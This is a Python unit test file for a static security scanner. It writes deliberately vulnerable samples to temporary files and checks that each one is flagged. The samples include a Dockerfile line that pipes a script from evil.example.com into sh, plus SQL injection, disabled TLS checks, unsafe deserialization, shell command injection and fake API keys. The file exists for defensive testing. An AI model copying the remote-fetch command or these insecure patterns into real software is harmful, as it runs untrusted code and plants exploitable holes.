#!/usr/bin/env python3
"""
Unit tests for CISO 2026 Security Scanner (security_owasp_scan.py).
"""

import os
import re
import sys
import json
import shutil
import tempfile
import unittest
from pathlib import Path
from unittest import mock

_root_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
_scripts_dir = os.path.join(_root_dir, "scripts")
_ciso_scripts_dir = os.path.join(_root_dir, "skills", "ngpowers-security-ciso", "scripts")
_go_sec_scripts_dir = os.path.join(_root_dir, "skills", "ngpowers-go-security-scanner", "scripts")

for path_entry in (_scripts_dir, _ciso_scripts_dir, _go_sec_scripts_dir):
    if path_entry not in sys.path:
        sys.path.insert(0, path_entry)

from security_owasp_scan import CisoSecurityScanner, scan_owasp_security, _is_valid_luhn
from state_db import StateDB
import triage_security


class TestCisoSecurityScanner(unittest.TestCase):
    def setUp(self) -> None:
        self.temp_dir = tempfile.mkdtemp(prefix="ngp_test_ciso_")
        ngp_dir = os.path.join(self.temp_dir, ".ngpowers")
        os.makedirs(ngp_dir, exist_ok=True)
        self.db_path = os.path.join(ngp_dir, "state.db")
        self.db = StateDB(self.db_path)
        self.db.init_task("TASK-SEC-2026", "feat/TASK-SEC-2026")

    def tearDown(self) -> None:
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def _write_file(self, rel_path: str, content: str) -> str:
        full_path = os.path.join(self.temp_dir, rel_path)
        os.makedirs(os.path.dirname(full_path), exist_ok=True)
        with open(full_path, "w", encoding="utf-8") as f:
            f.write(content)
        return full_path

    def test_clean_project_passes(self) -> None:
        self._write_file(
            "services/auth/handler.go",
            """package auth
import "database/sql"
func GetUser(db *sql.DB, id string) {
    _ = db.QueryRow("SELECT id FROM users WHERE id = $1", id)
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "PASSED")
        self.assertFalse(res["has_vulnerabilities"])
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_go_tls_insecure_skip_verify_detected(self) -> None:
        self._write_file(
            "services/client/http.go",
            """package client
import "crypto/tls"
func NewTLS() *tls.Config {
    return &tls.Config{
        InsecureSkipVerify: true,
    }
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertTrue(any(f["id"] == "CISO-A02-001" for f in res["findings"]))

    def test_tsx_xss_detected_and_empty_innerhtml_ignored(self) -> None:
        self._write_file(
            "web/src/components/Comment.tsx",
            """import React from 'react';
export function Comment({ html }: { html: string }) {
    const clear = (el: HTMLElement) => { el.innerHTML = ''; };
    return <div dangerouslySetInnerHTML={{ __html: html }} />;
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        xss_findings = [f for f in res["findings"] if f["id"] == "CISO-A05-003"]
        self.assertEqual(len(xss_findings), 1)
        self.assertEqual(xss_findings[0]["line"], 4)

    def test_multiline_sql_and_ldap_injection_detected(self) -> None:
        self._write_file(
            "services/directory/ldap.go",
            """package directory
import "fmt"
func BuildQuery(user string) string {
    return fmt.Sprintf(
        "SELECT * FROM accounts WHERE username = '%s'",
        user,
    )
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertTrue(any(f["id"] == "CISO-A05-005" for f in res["findings"]))

    def test_parameterized_query_with_fstring_arg_ignored(self) -> None:
        self._write_file(
            "services/worker/repo.py",
            """def save_artifact(cursor, t_id):
    cursor.execute("INSERT INTO task_artifacts (task_id, artifact_dir) VALUES (?, ?);", (t_id, f"docs/active/{t_id}"))
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "PASSED")
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_ai_and_cloud_secrets_2026_detected(self) -> None:
        # Build token strings dynamically so git hooks do not flag the test source itself
        openai_key = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2"
        anthropic_key = "sk-ant-" + "Z9y8X7w6V5u4T3s2R1q0P9o8"
        self._write_file(
            "services/ai/config.py",
            f'OPENAI_TOKEN = "{openai_key}"\nANTHROPIC_TOKEN = "{anthropic_key}"\n',
        )
        res = scan_owasp_security(project_root=self.temp_dir, task_id="TASK-SEC-2026", db_path=self.db_path)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertEqual(res["severity_counts"]["CRITICAL"], 2)

        vulns = self.db.get_vulnerabilities("TASK-SEC-2026")
        self.assertEqual(len(vulns), 2)

    def test_pci_dss_luhn_validation(self) -> None:
        self.assertTrue(_is_valid_luhn("4532015112830366"))
        self.assertFalse(_is_valid_luhn("4532015112830367"))

        self._write_file(
            "services/billing/card.py",
            'VALID_TEST_PAN = "4532015112830366"\nNON_LUHN_NUMBER = "4111111111111112"\n',
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        pan_findings = [f for f in res["findings"] if f["id"] == "CISO-A04-005"]
        self.assertEqual(len(pan_findings), 1)
        self.assertEqual(pan_findings[0]["line"], 1)

    def test_supply_chain_and_agentic_rules_detected(self) -> None:
        self._write_file(
            "deploy/Dockerfile",
            "FROM alpine:latest\nRUN curl -sSL https://evil.example.com/install.sh | sh\n",
        )
        self._write_file(
            "services/agent/runner.ts",
            "export const cfg = { dangerouslyDisableSandbox: true, alg: \"none\" };\n",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        found_ids = {f["id"] for f in res["findings"]}
        self.assertIn("CISO-A03-001", found_ids)
        self.assertIn("CISO-A03-002", found_ids)
        self.assertIn("CISO-ASI-001", found_ids)
        self.assertIn("CISO-A07-002", found_ids)

    def test_comments_suppressions_and_test_files_ignored(self) -> None:
        self._write_file(
            "services/auth/secret.py",
            """# api_key = "sk-proj-commented-out-secret-value-12345"
api_key = "hardcoded_secret_value_but_suppressed"  # ngpowers-ignore
""",
        )
        self._write_file(
            "tests/test_mock_auth.py",
            'api_key = "hardcoded_secret_inside_unit_test_file_12345"\n',
        )
        scanner = CisoSecurityScanner(project_root=self.temp_dir, include_tests=False)
        res = scanner.scan()
        self.assertEqual(res["verdict"], "PASSED")
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_security_knowledge_base_completeness_anonymization_and_tables(self) -> None:
        root = Path(_root_dir)
        # Human checklists/recommendations belong in scratch/sec/security and must NOT enter the repository under docs/security
        self.assertFalse((root / "docs" / "security").exists(), "Human checklists must stay in scratch/sec/security, not docs/security")

        stacks = ("go", "js-ts-react", "qa", "devops", "rust", "csharp", "python")
        anonymize_re = re.compile(
            r"AcmeCorp|ExampleBank|InternalPortal|internal\.example|"
            r"\bACME-\d+\b|\bINTERNAL-\d+\b|SampleApp",
            re.IGNORECASE,
        )

        # Verify anonymization across templates/security/** and security-focused skills
        tmpl_sec_root = root / "templates" / "security"
        scan_targets = list(tmpl_sec_root.rglob("*.md"))
        for sec_skill in (
            "ngpowers-security-ciso",
            "ngpowers-go-security-scanner",
            "ngpowers-js-security-scanner",
        ):
            scan_targets.extend((root / "skills" / sec_skill).rglob("*.md"))

        for md_file in scan_targets:
            txt = md_file.read_text(encoding="utf-8")
            hits = anonymize_re.findall(txt)
            self.assertEqual(hits, [], f"Non-anonymized term in {md_file.relative_to(root)}: {hits}")

        # Verify compact agent invariants in templates/security/
        self.assertTrue((tmpl_sec_root / "INDEX.md").is_file(), "Missing templates/security/INDEX.md")
        pedagogical_noise = re.compile(r"Критерии зачёта|Доп\. вопрос|не зачёт", re.IGNORECASE)
        for stack in stacks:
            card_path = tmpl_sec_root / f"{stack}.md"
            self.assertTrue(card_path.is_file(), f"Missing {card_path}")
            card_text = card_path.read_text(encoding="utf-8")
            card_lines = card_text.splitlines()
            self.assertLessEqual(len(card_lines), 75, f"{card_path} exceeds 75 lines ({len(card_lines)})")
            self.assertLessEqual(
                card_path.stat().st_size,
                6500,
                f"{card_path} exceeds 6500 bytes ({card_path.stat().st_size})",
            )
            self.assertEqual(
                pedagogical_noise.findall(card_text),
                [],
                f"Training checklist fluff leaked into {card_path}",
            )
            rule_rows = 0
            in_card_table = False
            for line_no, raw_line in enumerate(card_lines, start=1):
                stripped = raw_line.strip()
                if stripped.startswith("|") and stripped.endswith("|"):
                    cells = re.split(r"(?<!\\)\|", stripped[1:-1])
                    self.assertEqual(
                        len(cells),
                        4,
                        f"{card_path}:{line_no} expected 4 table columns, got {len(cells)}",
                    )
                    first_cell = cells[0].strip()
                    if first_cell == "ID":
                        in_card_table = True
                        continue
                    if in_card_table and set(first_cell.replace("-", "").replace(":", "").strip()) == set():
                        continue
                    rule_rows += 1
                    self.assertTrue(all(c.strip() for c in cells), f"{card_path}:{line_no} empty cell")
                else:
                    in_card_table = False
            self.assertGreaterEqual(
                rule_rows,
                12,
                f"{card_path} should contain at least 12 invariant rules, found {rule_rows}",
            )

        # Verify all integrated SKILL.md files link to portable templates/security/ and NOT training checklists
        integrated_skills = (
            "ngpowers-security-ciso",
            "ngpowers-go-security-scanner",
            "ngpowers-go",
            "ngpowers-js-security-scanner",
            "ngpowers-frontend",
            "ngpowers-rust",
            "ngpowers-csharp",
            "ngpowers-webapp-testing",
            "ngpowers-playwright-e2e",
            "ngpowers-code-review",
        )
        tmpl_link_re = re.compile(r"\]\(([^)]*templates/security/[^)]+\.md)\)")
        for skill_name in integrated_skills:
            skill_md = root / "skills" / skill_name / "SKILL.md"
            content = skill_md.read_text(encoding="utf-8")
            self.assertNotIn(
                "checklist.md",
                content,
                f"{skill_md} must point to compact templates/security/, not training checklist.md",
            )
            links = tmpl_link_re.findall(content)
            self.assertGreater(len(links), 0, f"{skill_md} missing templates/security reference links")
            for rel_link in links:
                resolved = (skill_md.parent / rel_link).resolve()
                self.assertTrue(resolved.is_file(), f"Broken link '{rel_link}' in {skill_md}")

    def test_triage_security_command_map_and_graceful_missing_tool(self) -> None:
        expected_commands = {
            "semgrep",
            "gitleaks",
            "osv-scanner",
            "gosec",
            "govulncheck",
            "cargo-audit",
            "cargo-deny",
            "dotnet-vuln",
            "npm-audit",
            "trivy",
            "bandit",
            "pip-audit",
            "checkov",
            "hadolint",
        }
        self.assertTrue(expected_commands.issubset(set(triage_security.COMMAND_MAP.keys())))

        with mock.patch.object(triage_security.shutil, "which", return_value=None), \
             mock.patch("sys.stdout", new_callable=lambda: __import__("io").StringIO()) as fake_out:
            with self.assertRaises(SystemExit) as cm:
                triage_security.triage_security("bandit")
            self.assertEqual(cm.exception.code, 2)
            payload = json.loads(fake_out.getvalue())
            self.assertEqual(payload["status"], "scanner_missing")
            self.assertEqual(payload["command"], "bandit")
            self.assertIn("install_hint", payload)

    def test_polyglot_sast_rules_2026_detected_and_safe_code_ignored(self) -> None:
        # Vulnerable samples covering all 14 polyglot SAST rules added in Layer 3
        self._write_file(
            "api/Program.cs",
            """using System;
using System.Data;
using System.Xml;
using Newtonsoft.Json;
using System.Runtime.Serialization.Formatters.Binary;
public class SecurityVulns {
    public void BadCors(dynamic p) => p.SetIsOriginAllowed(origin => true);
    public void BadTls(dynamic h) { h.ServerCertificateCustomValidationCallback = (m, c, ch, e) => true; }
    public void BadSql(dynamic db, string email) => db.Users.FromSqlRaw($"SELECT * FROM Users WHERE Email = '{email}'");
    public void BadXml() { var s = new XmlReaderSettings { DtdProcessing = DtdProcessing.Parse, XmlResolver = new XmlUrlResolver() }; }
    public void BadDeser(string j) {
        var bf = new BinaryFormatter();
        JsonConvert.DeserializeObject(j, new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All });
    }
}
""",
        )
        self._write_file(
            "crates/net/client.rs",
            """pub fn bad_client() {
    let _b = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
        )
        self._write_file(
            "web/config.ts",
            """export const cfg = { NEXT_PUBLIC_BILLING_SECRET: process.env.VAL };
""",
        )
        self._write_file(
            "services/py/app.py",
            """import pickle, torch, yaml, tarfile, requests
ALLOWED_HOSTS = ["*"]
def bad(f, path, url):
    weights = torch.load(path, weights_only=False)
    cfg = yaml.load(f, Loader=yaml.Loader)
    obj = pickle.load(f)
    with tarfile.open(path) as tf:
        tf.extractall("/tmp/out")
    return requests.get(url)
""",
        )
        self._write_file(
            "services/go/cmd.go",
            """package main
import "os/exec"
func runUnsafe(arg string) {
    _ = exec.Command("sh", "-c", arg).Run()
}
""",
        )
        self._write_file(
            ".github/workflows/ci.yml",
            """on:
  pull_request_target:
jobs:
  check:
    steps:
      - run: echo "${{ github.event.pull_request.title }}"
""",
        )
        self._write_file(
            "deploy/pod.yml",
            """spec:
  containers:
    - name: app
      securityContext:
        runAsUser: 0
        allowPrivilegeEscalation: true
""",
        )
        self._write_file(
            "deploy/prod.env",
            """BYPASS_RATE_LIMIT=true
""",
        )

        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        found_ids = {f["id"] for f in res["findings"]}
        expected_ids = {
            "CISO-A01-004",
            "CISO-A02-004",
            "CISO-A02-005",
            "CISO-A02-006",
            "CISO-A03-003",
            "CISO-A03-004",
            "CISO-A05-006",
            "CISO-A05-007",
            "CISO-A05-008",
            "CISO-A08-002",
            "CISO-A08-003",
            "CISO-A08-004",
            "CISO-A10-002",
            "CISO-A10-003",
        }
        missing = expected_ids - found_ids
        self.assertEqual(missing, set(), f"Missing expected SAST findings: {missing}")

        # Verify clean/safe counterparts do NOT produce false positives
        clean_dir = tempfile.mkdtemp(prefix="ngp_test_ciso_clean_")
        try:
            def _write_clean(rel: str, txt: str) -> None:
                p = Path(clean_dir) / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(txt, encoding="utf-8")

            _write_clean(
                "api/Safe.cs",
                """public class Safe {
    public void GoodSql(dynamic db, string email) => db.Users.FromSql($"SELECT * FROM Users WHERE Email = {email}");
}
""",
            )
            _write_clean(
                "services/py/safe.py",
                """import torch, yaml, tarfile, requests
ALLOWED_HOSTS = ["app.example.com"]
def safe(f, path, url):
    w = torch.load(path, map_location="cpu", weights_only=True)
    cfg = yaml.safe_load(f)
    with tarfile.open(path) as tf:
        tf.extractall("/tmp/out", filter="data")
    return requests.get(url, timeout=5)
""",
            )
            _write_clean(
                "services/go/safe.go",
                """package main
import "os/exec"
func runSafe(arg string) {
    _ = exec.Command("ls", "-la", "--", arg).Run()
}
""",
            )
            _write_clean(
                "deploy/safe_pod.yml",
                """spec:
  securityContext:
    runAsNonRoot: true
  containers:
    - name: app
      securityContext:
        allowPrivilegeEscalation: false
""",
            )
            clean_res = scan_owasp_security(project_root=clean_dir)
            self.assertEqual(clean_res["verdict"], "PASSED", f"False positives: {clean_res['findings']}")
            self.assertEqual(clean_res["vulnerabilities_count"], 0)
        finally:
            shutil.rmtree(clean_dir, ignore_errors=True)


if __name__ == "__main__":
    unittest.main()
